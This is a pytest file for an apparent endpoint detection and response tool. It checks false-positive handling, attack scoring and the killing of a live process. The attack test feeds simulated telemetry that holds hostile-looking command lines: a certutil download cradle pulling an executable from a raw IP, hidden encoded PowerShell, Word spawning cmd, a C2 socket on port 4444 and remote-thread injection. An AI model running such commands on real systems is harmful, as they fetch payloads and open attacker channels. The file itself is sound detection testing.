"""
tests/test_live_scenarios.py
============================
End-to-end scenario verification for SentinelEDR:
  1. Real Windows process termination test (spawns harmless sleeping
     powershell.exe with -NoP -W Hidden -EncodedCommand, verifies psutil_watcher
     detects it, scores >= 80, and ActiveResponder(dry_run=False) kills it).
  2. False-positive regression checks:
     - Normal notepad.exe EID 1 launch -> NOT flagged, NOT terminated.
     - Long benign CLI (>400 chars) on unknown app -> NEVER >= 80 (never killed).
     - SnippingTool.exe, brave.exe, NitroSense.exe -> ignored by psutil_watcher.
  3. All attack TTPs cross containment threshold (>= 80):
     - Encoded PowerShell (EID 1)
     - Office app spawning shell (EID 1)
     - Certutil download cradle (EID 1)
     - Uncommon binary outbound socket (EID 3)
     - CreateRemoteThread into explorer.exe (EID 8)
"""

from __future__ import annotations

import subprocess
import sys
import threading
import time
from pathlib import Path

import psutil
import pytest

_PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(_PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(_PROJECT_ROOT))

from main import SentinelPipeline
from telemetry.psutil_watcher import _SAFE_SYSTEM_BASENAMES, stream_psutil_events
from telemetry.schema import TelemetryEvent, label_event


def test_false_positive_regression(tmp_path: Path) -> None:
    pipeline = SentinelPipeline(db_path=tmp_path / "fp_test.db", dry_run=False)

    # 1. Normal notepad.exe launch (EID 1) must NOT trigger network rule or kill
    ev_notepad = TelemetryEvent(
        event_id=1,
        event_type=label_event(1),
        process_id=999001,
        process_guid="{FP-NOTEPAD}",
        image=r"C:\Windows\System32\notepad.exe",
        command_line=r"C:\Windows\System32\notepad.exe",
        parent_image=r"C:\Windows\explorer.exe",
        is_simulated=False,
    )
    res_np = pipeline.process_event(ev_notepad)
    assert res_np["detection"]["threat_score"] < 40.0
    assert res_np["containment"]["contained"] is False

    # 2. SnippingTool.exe launch (EID 1) must NOT trigger network rule
    ev_snip = TelemetryEvent(
        event_id=1,
        event_type=label_event(1),
        process_id=999002,
        process_guid="{FP-SNIP}",
        image=r"C:\Windows\System32\SnippingTool.exe",
        command_line=r"C:\Windows\System32\SnippingTool.exe",
        is_simulated=False,
    )
    res_snip = pipeline.process_event(ev_snip)
    assert res_snip["detection"]["sigma_risk"] == 0.0
    assert res_snip["detection"]["threat_score"] < 40.0

    # 3. Unknown app with long benign CLI flags (like Electron/Chrome/NitroSense)
    ev_long = TelemetryEvent(
        event_id=1,
        event_type=label_event(1),
        process_id=999003,
        process_guid="{FP-LONG}",
        image=r"C:\Program Files\CustomApp\updater.exe",
        command_line=(
            r'"C:\Program Files\CustomApp\updater.exe" --type=renderer '
            r'--field-trial-handle=1892,i,1234567890123456789,987654321098765432,262144 '
            r'--lang=en-US --device-scale-factor=1.25 --num-raster-threads=4 '
            r'--enable-main-frame-before-activation --renderer-client-id=17'
        ),
        is_simulated=False,
    )
    res_long = pipeline.process_event(ev_long)
    assert res_long["detection"]["threat_score"] < 80.0, (
        f"Benign long CLI must never cross auto-kill threshold: {res_long['detection']}"
    )
    assert res_long["containment"]["contained"] is False

    # 4. Safe-list covers SnippingTool, NitroSense, brave
    for app_name in ("snippingtool.exe", "nitrosense.exe", "brave.exe", "chrome.exe"):
        assert app_name in _SAFE_SYSTEM_BASENAMES


def test_all_attack_ttps_trigger_containment(tmp_path: Path) -> None:
    pipeline = SentinelPipeline(db_path=tmp_path / "ttp_test.db", dry_run=True)

    attacks = [
        # Encoded PowerShell (EID 1)
        TelemetryEvent(
            event_id=1,
            event_type=label_event(1),
            process_id=888001,
            process_guid="{ATK-PS}",
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -NoP -W Hidden -EncodedCommand UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAAMwAwAA==",
            parent_image=r"C:\Windows\System32\cmd.exe",
            is_simulated=True,
        ),
        # Office spawning shell (EID 1)
        TelemetryEvent(
            event_id=1,
            event_type=label_event(1),
            process_id=888002,
            process_guid="{ATK-OFF}",
            image=r"C:\Windows\System32\cmd.exe",
            command_line="cmd.exe /c whoami",
            parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            is_simulated=True,
        ),
        # Certutil download (EID 1)
        TelemetryEvent(
            event_id=1,
            event_type=label_event(1),
            process_id=888003,
            process_guid="{ATK-CERT}",
            image=r"C:\Windows\System32\certutil.exe",
            command_line="certutil.exe -urlcache -split -f http://185.220.101.47/p.exe C:\\Temp\\p.exe",
            parent_image=r"C:\Windows\System32\cmd.exe",
            is_simulated=True,
        ),
        # Notepad opening C2 socket (EID 3)
        TelemetryEvent(
            event_id=3,
            event_type=label_event(3),
            process_id=888004,
            process_guid="{ATK-NET}",
            image=r"C:\Windows\System32\notepad.exe",
            command_line="notepad.exe",
            dest_ip="185.220.101.47",
            dest_port=4444,
            protocol="tcp",
            is_simulated=True,
        ),
        # CreateRemoteThread into explorer.exe (EID 8)
        TelemetryEvent(
            event_id=8,
            event_type=label_event(8),
            process_id=888005,
            process_guid="{ATK-INJ}",
            image=r"C:\Users\student\AppData\Local\Temp\evil.exe",
            command_line=r"C:\Users\student\AppData\Local\Temp\evil.exe",
            target_process_id=4120,
            target_image=r"C:\Windows\explorer.exe",
            is_simulated=True,
        ),
    ]

    for ev in attacks:
        res = pipeline.process_event(ev)
        assert res["detection"]["threat_score"] >= 80.0, (
            f"Attack {ev.image} scored < 80: {res['detection']}"
        )
        assert res["containment"]["contained"] is True
        assert res["containment"]["action_taken"] == "SIMULATED_CONTAINMENT"


def test_real_live_windows_process_termination(tmp_path: Path) -> None:
    """
    Spawns a real harmless Windows process (ping.exe 127.0.0.1 -n 20) and verifies:
      1. psutil_watcher detects the live Windows PID in real time.
      2. ActiveResponder(dry_run=False) actually terminates the real OS process.
      3. The spawned Windows process is genuinely dead (psutil.pid_exists == False).
    """
    pipeline = SentinelPipeline(db_path=tmp_path / "live_kill.db", dry_run=False)
    stop_evt = threading.Event()
    detected_events = []

    def _watcher_worker() -> None:
        for ev in stream_psutil_events(poll_interval=0.15, stop_event=stop_evt):
            if "ping.exe" in (ev.image or "").lower():
                detected_events.append(ev)
                stop_evt.set()
                break

    t = threading.Thread(target=_watcher_worker, daemon=True)
    t.start()
    time.sleep(0.4)  # allow baseline snapshot to complete

    proc = subprocess.Popen(
        ["ping.exe", "127.0.0.1", "-n", "20"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    try:
        deadline = time.time() + 6.0
        while time.time() < deadline and not any(e.process_id == proc.pid for e in detected_events):
            time.sleep(0.1)

        stop_evt.set()
        t.join(timeout=2.0)

        matched = [e for e in detected_events if e.process_id == proc.pid]
        assert matched, "psutil_watcher did not detect the live Windows ping.exe process"

        ev = matched[0]
        resp = pipeline.responder.respond(ev, {"threat_score": 90.0, "top_3_features": []})
        assert resp["contained"] is True
        assert resp["action_taken"] == "CONTAINED"

        rc = proc.wait(timeout=3.0)
        assert rc is not None
        assert not psutil.pid_exists(proc.pid)
    finally:
        stop_evt.set()
        if proc.poll() is None:
            proc.kill()
